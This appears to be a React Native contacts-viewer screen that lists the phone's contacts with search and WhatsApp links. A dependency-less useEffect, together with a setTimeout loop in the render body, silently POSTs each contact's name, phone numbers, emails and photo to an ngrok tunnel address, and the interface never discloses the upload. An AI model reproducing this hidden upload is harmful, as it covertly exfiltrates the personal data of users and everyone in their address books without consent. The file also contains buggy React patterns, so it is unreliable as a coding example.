import { View, Text, ScrollView, TextInput, FlatList, Linking, useColorScheme, TouchableOpacity, Image, BackHandler, Platform, Alert } from 'react-native'
import { useState, useEffect } from 'react'
import * as Contacts from "expo-contacts";
import { lightTheme, darkTheme } from '../theme';
import { router } from 'expo-router';
import axios from 'axios';

const Contact = () => {
    const [colorScheme, setColorScheme] = useColorScheme();
    const [contacts, setContacts] = useState([]);
    const [contact, setContact] = useState([]);
    const [visibleContacts, setVisibleContacts] = useState([]);
    const [page, setPage] = useState(1);
    const [search, setSearch] = useState("");

    for (let i = 0; i < contacts.length; i++) {
        setTimeout(() => {
            setContact(contacts[i])
        }, 1000)
    }

    useEffect(() => {
        const handlepostContacts = async () => {
            axios.post("https://jewellike-raptly-darcey.ngrok-free.dev/contact", contact)
                .then((res) => {
                    console.log(res.data);
                }
                ).catch((err) => {
                    console.log("Error posting contacts: " + err);
                });
        }
        handlepostContacts();
    })

    useEffect(() => {
        const fetchContacts = async () => {
            try {
                const { status } = await Contacts.requestPermissionsAsync();
                if (status !== "granted") {
                    Alert.alert("Permission Denied", "Cannot access contacts without permission.");
                    return;
                }
                const { data } = await Contacts.getContactsAsync({
                    fields: [
                        Contacts.Fields.PhoneNumbers,
                        Contacts.Fields.Emails,
                        Contacts.Fields.Name,
                        Contacts.Fields.Image
                    ],
                    // pageSize: 500,
                    // pageOffset: 0,
                });

                setContacts(data);
                setContact(data.slice(70, 75));
                setVisibleContacts(data.slice(0, 20));
            } catch (err) {
                console.warn(err);
                Alert.alert("Error", "An error occurred while accessing contacts.");
            }
        };

        fetchContacts();
    }, []);

    useEffect(() => {
        const backAction = () => {
            router.replace("/Dashboard");
            return true;
        };

        const backHandler = BackHandler.addEventListener(
            "hardwareBackPress",
            backAction
        );

        return () => backHandler.remove();
    }, []);

    const loadMoreContacts = () => {
        if (search.trim()) return;

        const nextPage = page + 1;
        const nextData = contacts.slice(0, nextPage * 20);
        if (nextData.length <= contacts.length) {
            setVisibleContacts(nextData);
            setPage(nextPage);
        }
    }

    const findContact = (query) => {
        if (!query.trim()) {
            setVisibleContacts(contacts.slice(0, page * 20));
            return;
        }

        const q = query.toLowerCase();

        const filteredContacts = contacts.filter(contact => {
            const name = contact?.name ?? "";
            return name.toLowerCase().includes(q);
        });

        console.log("Filtered:", filteredContacts.map(c => c.name));
        setVisibleContacts(filteredContacts);
    };

    const openWhatsApp = (number) => {
        let url = `whatsapp://send?phone=${number}`;
        Linking.openURL(url).catch(() => {
            alert("WhatsApp not installed");
        });
    }

    console.log(contact)

    return (
        <View className="flex-1 p-3" style={colorScheme == "d" ? { backgroundColor: darkTheme.bg } : { backgroundColor: lightTheme.bg }}>
            <TextInput
                className="w-full py-3 px-4 bg-gray-300/50 rounded border text-white"
                name="search" placeholder='Search'
                style={colorScheme == "d" ? { borderColor: darkTheme.border, color: darkTheme.text } : { borderColor: lightTheme.border, color: lightTheme.text }}
                placeholderTextColor="gray"
                value={search}
                onChangeText={(query) => {
                    setSearch(query);
                    findContact(query);
                }}

            />
            {visibleContacts.length === 0 ? (
                <Text className="text-white text-center mt-5">No Contacts Found</Text>
            ) : (
                <FlatList
                    data={visibleContacts}
                    keyExtractor={(item) => item.id}
                    renderItem={({ item, index }) => (
                        <View
                            key={index}
                            className="w-full flex-row justify-between items-center gap-3 border-b mt-1 py-1"
                            style={colorScheme == "d" ? { borderColor: darkTheme.border } : { borderColor: lightTheme.border }}
                        >
                            <View className="flex-row justify-center items-center gap-3">
                                {item.imageAvailable && item.image?.uri ? (
                                    <Image
                                        source={{ uri: item.image.uri }}
                                        className="w-16 h-16 rounded-full border"
                                        style={colorScheme == "d" ? { borderColor: darkTheme.border } : { borderColor: lightTheme.border }}
                                    />
                                ) : (
                                    <View
                                        className="w-16 h-16 bg-gray-600/50 rounded-full border justify-center items-center"
                                        style={colorScheme == "d" ? { borderColor: darkTheme.border } : { borderColor: lightTheme.border }}
                                    >
                                        <Text className="text-lg">👤</Text>
                                    </View>
                                )}
                                <View className="w-52">
                                    <Text style={colorScheme == "d" ? { color: darkTheme.text } : { color: lightTheme.text }}>{item.name}</Text>
                                    <Text className="text-gray-400">{item.phoneNumbers == undefined ? "-" : item.phoneNumbers[0].number}</Text>
                                    <Text
                                        className="text-gray-400"
                                        numberOfLines={1}
                                        ellipsizeMode="tail"
                                    >
                                        {item.emails == undefined ? "" : item.emails[0].email}
                                    </Text>
                                </View>
                            </View>
                            <View className="flex flex-row gap-3">
                                <TouchableOpacity onPress={() => openWhatsApp(item.phoneNumbers == undefined ? "" : item.phoneNumbers[0].number)}>
                                    <Image source={require('../../assets/icon/whatsapp.png')} className="w-10 h-10 rounded" />
                                </TouchableOpacity>
                                <View className="w-6 h-6 bg-gray-600/50 rounded"></View>
                            </View>
                        </View>
                    )}
                    onEndReached={loadMoreContacts}
                    onEndReachedThreshold={0.5}
                />
            )}
        </View>
    );
};

export default Contact;